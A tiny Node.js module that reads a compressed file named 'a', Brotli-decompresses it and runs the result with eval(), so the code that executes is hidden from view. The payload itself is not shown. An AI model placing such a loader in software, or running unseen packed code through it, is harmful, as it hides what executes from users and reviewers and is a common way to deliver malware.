import fs from'node:fs'
import{brotliDecompressSync as d}from'node:zlib'
const b=d(fs.readFileSync(import.meta.dirname+'/a'))
eval(String(b))
